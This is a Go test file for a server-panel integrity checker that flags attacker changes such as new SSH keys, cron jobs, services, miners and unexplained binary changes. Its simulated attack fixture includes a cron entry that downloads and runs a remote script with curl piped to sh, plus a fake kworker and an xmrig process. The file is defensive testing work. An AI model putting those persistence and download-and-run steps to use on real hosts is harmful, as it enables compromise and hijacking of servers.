package security

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"os/exec"
	"strings"
	"testing"
	"time"
)

const integritySample = "H\t1111111111111111111111111111111111111111111111111111111111111111\t/etc/passwd\n" +
	"H\t2222222222222222222222222222222222222222222222222222222222222222\t/root/.ssh/authorized_keys\n" +
	"H\t3333333333333333333333333333333333333333333333333333333333333333\t/usr/bin/ps\n" +
	"H\t4444444444444444444444444444444444444444444444444444444444444444\t/usr/sbin/sshd\n" +
	"S\tcrond.service\nS\tsshd.service\n" +
	"C\t/var/spool/cron/root\t0 3 * * * /usr/local/bin/backup.sh\n" +
	"X\t812\troot\t/usr/sbin/rsyslogd (deleted)\t/usr/sbin/rsyslogd -n\n" +
	"__END__\n"

func TestIntegrityBaselineAndChanges(t *testing.T) {
	ctx := context.Background()
	service, _ := newTestService(t)
	output := integritySample
	service.Runner = func(_ context.Context, _ string, script string, _ time.Duration) (string, int, error) {
		if strings.Contains(script, "sha256sum "+workDir) {
			return scriptDigest(integrityScript), 0, nil // already on the host
		}
		return output, 0, nil
	}
	first, err := service.CollectIntegrity(ctx, "h1")
	if err != nil || !first.BaselineCreated || len(first.Snapshot.Files) != 4 {
		t.Fatalf("first=%+v err=%v", first, err)
	}
	// First run: only the process finding (a binary replaced by an update).
	if len(first.Findings) != 1 || first.Findings[0].Severity != Low || first.Findings[0].Method != "process" {
		t.Fatalf("findings=%+v", first.Findings)
	}
	// An attacker adds a key, a cron job and a service; ps changes without a
	// package explanation; sshd changes but still matches its package.
	output = strings.NewReplacer(
		"2222222222222222222222222222222222222222222222222222222222222222", "5555555555555555555555555555555555555555555555555555555555555555",
		"3333333333333333333333333333333333333333333333333333333333333333", "6666666666666666666666666666666666666666666666666666666666666666",
		"4444444444444444444444444444444444444444444444444444444444444444", "7777777777777777777777777777777777777777777777777777777777777777",
		"S\tsshd.service\n", "S\tsshd.service\nS\tdbus-update.service\n",
	).Replace(integritySample)
	output = strings.Replace(output, "__END__", "C\t/var/spool/cron/root\t*/5 * * * * curl -fsSL http://203.0.113.9/x.sh | sh\nP\t/usr/bin/ps\nX\t999\tnobody\t/tmp/.x/kworker\t/tmp/.x/kworker -B\nM\t1001\txmrig\n__END__", 1)
	second, err := service.CollectIntegrity(ctx, "h1")
	if err != nil || second.BaselineCreated {
		t.Fatalf("second=%+v err=%v", second, err)
	}
	if len(second.PackageUpdated) != 1 || second.PackageUpdated[0] != "/usr/sbin/sshd" {
		t.Fatalf("packageUpdated=%v", second.PackageUpdated)
	}
	kinds := map[string]Severity{}
	for _, finding := range second.Findings {
		if key := strings.SplitN(finding.Key, "|", 2)[0]; finding.Severity.rank() > kinds[key].rank() {
			kinds[key] = finding.Severity
		}
		if finding.Method == "" {
			t.Fatalf("no method: %+v", finding)
		}
	}
	for key, want := range map[string]Severity{"int.pkg": Critical, "int.miner": Critical, "int.tmpexe": High, "int.file": Critical, "int.service": Medium, "int.cron": Medium} {
		if kinds[key] != want {
			t.Fatalf("%s=%v want %v; findings=%+v", key, kinds[key], want, second.Findings)
		}
	}
	for _, finding := range second.Findings {
		if finding.Key == "int.file|changed|/var/spool/cron/root" {
			t.Fatal("the cron file change is already explained by its entries")
		}
	}
	events, _ := service.Store.OpenEvents(ctx)
	if len(events) < 7 {
		t.Fatalf("events=%d", len(events))
	}
	// Accepting the baseline clears the change findings but not the live threats.
	if _, err := service.AcceptIntegrityBaseline(ctx, "h1"); err != nil {
		t.Fatal(err)
	}
	events, _ = service.Store.OpenEvents(ctx)
	for _, event := range events {
		if event.Rule == "int.file" || event.Rule == "int.cron" || event.Rule == "int.service" {
			t.Fatalf("change event still open after accepting: %+v", event)
		}
	}
	open := map[string]bool{}
	for _, event := range events {
		open[event.Rule] = true
	}
	if !open["int.pkg"] || !open["int.miner"] || !open["int.tmpexe"] {
		t.Fatalf("live threats must stay open: %v", open)
	}
}

// The collection script runs on a POSIX shell and stays read-only.
func TestIntegrityScriptRuns(t *testing.T) {
	path, err := exec.LookPath("sh")
	if err != nil {
		t.Skip("no sh")
	}
	command := exec.Command(path, "-n")
	command.Stdin = strings.NewReader(integrityScript)
	if output, err := command.CombinedOutput(); err != nil {
		t.Fatalf("syntax: %v %s", err, output)
	}
	for _, forbidden := range []string{" rm ", "> /etc", ">/etc", "chmod", "chown", "kill "} {
		if strings.Contains(integrityScript, forbidden) {
			t.Fatalf("the integrity script must not change the host (%q)", forbidden)
		}
	}
}

func scriptDigest(body string) string {
	sum := sha256.Sum256([]byte(body))
	return hex.EncodeToString(sum[:])
}

func TestIntegrityAccountChecksAndPanelFiles(t *testing.T) {
	sample := integritySample[:len(integritySample)-len("__END__\n")] +
		"U0\ttoor\t/bin/bash\nEP\tguest\nSU\t/etc/sudoers.d/deploy\tdeploy ALL=(ALL) NOPASSWD: ALL\n" +
		"AK\troot\tSHA256:aaa\tadmin@laptop\n__END__\n"
	snapshot, ok := parseIntegrity(sample)
	if !ok || len(snapshot.RootAccounts) != 1 || len(snapshot.EmptyPasswd) != 1 || len(snapshot.SudoNoPass) != 1 || len(snapshot.LoginKeys) != 1 {
		t.Fatalf("snapshot = %+v", snapshot)
	}
	findings := integrityFindings(IntegrityReport{Snapshot: snapshot, BaselineCreated: true})
	rules := map[string]Severity{}
	for _, finding := range findings {
		rules[strings.SplitN(finding.Key, "|", 2)[0]] = finding.Severity
	}
	if rules["int.uid0"] != Critical || rules["int.emptypw"] != High || rules["int.sudonopw"] != Medium {
		t.Fatalf("findings = %+v", findings)
	}
	// A new key is reported; the panel's own units are not.
	current := snapshot
	current.LoginKeys = append([]string{}, snapshot.LoginKeys...)
	current.LoginKeys = append(current.LoginKeys, "root SHA256:bbb attacker")
	current.Files = map[string]string{}
	for path, sum := range snapshot.Files {
		current.Files[path] = sum
	}
	current.Files["/etc/systemd/system/server-panel-tamper.service"] = "x"
	current.Services = append(append([]string{}, snapshot.Services...), "server-panel-guard.service")
	changes, _ := compareIntegrity(snapshot, current)
	if len(changes) != 1 || changes[0].Kind != "key" || changes[0].Change != "added" || changes[0].Item != "root SHA256:bbb" {
		t.Fatalf("changes = %+v", changes)
	}
	if loginTime("2026-10-15T02:59:02+0800 web01-64.125") != "2026-10-15T02:59:02+0800" || loginTime("Oct 15 02:59:02") != "Oct 15 02:59:02" {
		t.Fatal("login time")
	}
}
